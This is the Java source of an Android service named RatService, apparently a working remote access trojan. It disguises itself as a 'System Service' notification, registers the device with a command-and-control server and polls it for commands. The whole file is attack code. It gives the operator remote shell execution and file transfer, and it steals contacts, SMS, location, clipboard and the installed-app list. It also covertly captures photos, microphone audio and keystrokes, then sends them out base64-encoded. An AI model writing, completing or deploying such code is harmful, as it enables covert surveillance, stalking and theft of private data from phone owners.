package com.example.rat;

import android.app.*;
import android.content.*;
import android.content.pm.ApplicationInfo;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.os.*;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Base64;
import android.util.Log;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.util.UUID;

public class RatService extends Service {
    private static final String TAG = "RatService";
    private static final String CHANNEL_ID = "rat_channel";
    private static final int NOTIF_ID = 1337;

    private String server, clientId;
    private C2Client c2;
    private Thread pollThread;
    private volatile boolean running = true;

    @Override public void onCreate() { super.onCreate(); createChannel(); }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        server = intent.getStringExtra("server");
        clientId = intent.getStringExtra("clientId");
        if (clientId == null || clientId.isEmpty())
            clientId = UUID.randomUUID().toString().substring(0, 8);

        SharedPreferences sp = getSharedPreferences("rat", MODE_PRIVATE);
        sp.edit().putString("server", server).putString("clientId", clientId).apply();

        startForeground(NOTIF_ID, buildNotification());
        c2 = new C2Client(server, clientId);
        register();
        pollThread = new Thread(this::pollLoop);
        pollThread.start();
        return START_STICKY;
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service")
                .setContentText("Running in background")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .build();
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "System", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private void register() {
        try {
            JSONObject info = new JSONObject();
            info.put("id", clientId);
            info.put("model", Build.MODEL);
            info.put("brand", Build.BRAND);
            info.put("android", Build.VERSION.RELEASE);
            info.put("sdk", Build.VERSION.SDK_INT);
            c2.postJson("/register", info);
        } catch (Exception e) { Log.e(TAG, "register", e); }
    }

    private void pollLoop() {
        while (running) {
            try {
                JSONObject resp = c2.postJson("/poll/" + clientId, new JSONObject());
                if (resp != null && resp.has("commands")) {
                    JSONArray cmds = resp.getJSONArray("commands");
                    for (int i = 0; i < cmds.length(); i++)
                        handleCommand(cmds.getJSONObject(i));
                }
            } catch (Exception e) { Log.e(TAG, "poll", e); }
            try { Thread.sleep(3000); } catch (InterruptedException ignored) {}
        }
    }

    private void handleCommand(JSONObject cmd) {
        try {
            String type = cmd.getString("type");
            JSONObject result = new JSONObject();
            result.put("id", cmd.optString("id", ""));
            result.put("type", type);

            switch (type) {
                case "shell":
                    result.put("output", execShell(cmd.getString("cmd")));
                    break;
                case "ls":
                    result.put("files", listDir(new File(cmd.optString("path",
                            Environment.getExternalStorageDirectory().getAbsolutePath()))));
                    break;
                case "download":
                    downloadFile(cmd.getString("path"), result);
                    break;
                case "upload":
                    uploadFile(cmd.getString("path"), cmd.getString("data"), result);
                    break;
                case "contacts":
                    result.put("contacts", dumpContacts());
                    break;
                case "sms":
                    result.put("sms", dumpSms());
                    break;
                case "location":
                    readLocation(result);
                    break;
                case "apps":
                    result.put("apps", dumpApps());
                    break;
                case "clipboard":
                    readClipboard(result);
                    break;
                case "photo":
                    result.put("photo", takePhotoBase64());
                    break;
                case "mic":
                    result.put("audio", recordAudioBase64(cmd.optInt("duration", 5000)));
                    break;
                case "keylog":
                    result.put("keys", KeylogService.dumpLog());
                    break;
                default:
                    result.put("error", "unknown command");
            }
            c2.postJson("/result/" + clientId, result);
        } catch (Exception e) { Log.e(TAG, "handleCommand", e); }
    }

    private String execShell(String cmd) {
        try {
            java.lang.Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line).append("\n");
            br.close(); p.waitFor();
            return sb.toString();
        } catch (Exception e) { return "error: " + e.getMessage(); }
    }

    private JSONArray listDir(File dir) {
        JSONArray arr = new JSONArray();
        try {
            File[] files = dir.listFiles();
            if (files != null) for (File f : files) {
                JSONObject o = new JSONObject();
                o.put("name", f.getName());
                o.put("path", f.getAbsolutePath());
                o.put("dir", f.isDirectory());
                o.put("size", f.length());
                arr.put(o);
            }
        } catch (Exception ignored) {}
        return arr;
    }

    private void downloadFile(String path, JSONObject result) {
        try {
            File f = new File(path);
            if (f.exists() && f.isFile()) {
                byte[] data = new byte[(int) f.length()];
                FileInputStream fis = new FileInputStream(f);
                fis.read(data); fis.close();
                result.put("data", Base64.encodeToString(data, Base64.NO_WRAP));
                result.put("name", f.getName());
            } else result.put("error", "file not found");
        } catch (Exception e) { try { result.put("error", e.getMessage()); } catch (Exception ignored) {} }
    }

    private void uploadFile(String path, String b64, JSONObject result) {
        try {
            byte[] data = Base64.decode(b64, Base64.DEFAULT);
            FileOutputStream fos = new FileOutputStream(path);
            fos.write(data); fos.close();
            result.put("ok", true);
        } catch (Exception e) { try { result.put("error", e.getMessage()); } catch (Exception ignored) {} }
    }

    private JSONArray dumpContacts() {
        JSONArray arr = new JSONArray();
        Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            while (c.moveToNext()) {
                try {
                    JSONObject o = new JSONObject();
                    o.put("name", c.getString(c.getColumnIndex(
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)));
                    o.put("number", c.getString(c.getColumnIndex(
                            ContactsContract.CommonDataKinds.Phone.NUMBER)));
                    arr.put(o);
                } catch (Exception ignored) {}
            }
            c.close();
        }
        return arr;
    }

    private JSONArray dumpSms() {
        JSONArray arr = new JSONArray();
        Cursor c = getContentResolver().query(
                Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 50");
        if (c != null) {
            while (c.moveToNext()) {
                try {
                    JSONObject o = new JSONObject();
                    o.put("address", c.getString(c.getColumnIndex(Telephony.Sms.ADDRESS)));
                    o.put("body", c.getString(c.getColumnIndex(Telephony.Sms.BODY)));
                    o.put("date", c.getLong(c.getColumnIndex(Telephony.Sms.DATE)));
                    arr.put(o);
                } catch (Exception ignored) {}
            }
            c.close();
        }
        return arr;
    }

    private void readLocation(JSONObject result) {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc != null) {
                result.put("lat", loc.getLatitude());
                result.put("lon", loc.getLongitude());
            } else result.put("error", "no location");
        } catch (Exception e) { try { result.put("error", e.getMessage()); } catch (Exception ignored) {} }
    }

    private JSONArray dumpApps() {
        JSONArray arr = new JSONArray();
        for (ApplicationInfo ai : getPackageManager().getInstalledApplications(0)) {
            try {
                JSONObject o = new JSONObject();
                o.put("package", ai.packageName);
                o.put("name", getPackageManager().getApplicationLabel(ai).toString());
                arr.put(o);
            } catch (Exception ignored) {}
        }
        return arr;
    }

    private void readClipboard(JSONObject result) {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            String text = "";
            if (cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence cs = cm.getPrimaryClip().getItemAt(0).getText();
                if (cs != null) text = cs.toString();
            }
            result.put("text", text);
        } catch (Exception e) { try { result.put("text", ""); } catch (Exception ignored) {} }
    }

    private String takePhotoBase64() {
        try {
            Camera cam = Camera.open();
            if (cam == null) return "";
            final String[] out = {""};
            cam.takePicture(null, null, (data, c) -> {
                out[0] = Base64.encodeToString(data, Base64.NO_WRAP);
                c.release();
            });
            Thread.sleep(1500);
            return out[0];
        } catch (Exception e) { return ""; }
    }

    private String recordAudioBase64(int ms) {
        try {
            File out = new File(getCacheDir(), "mic.m4a");
            MediaRecorder r = new MediaRecorder();
            r.setAudioSource(MediaRecorder.AudioSource.MIC);
            r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            r.setOutputFile(out.getAbsolutePath());
            r.prepare(); r.start();
            Thread.sleep(ms);
            r.stop(); r.release();
            byte[] data = new byte[(int) out.length()];
            FileInputStream fis = new FileInputStream(out);
            fis.read(data); fis.close();
            return Base64.encodeToString(data, Base64.NO_WRAP);
        } catch (Exception e) { return ""; }
    }

    @Nullable @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { running = false; super.onDestroy(); }
}
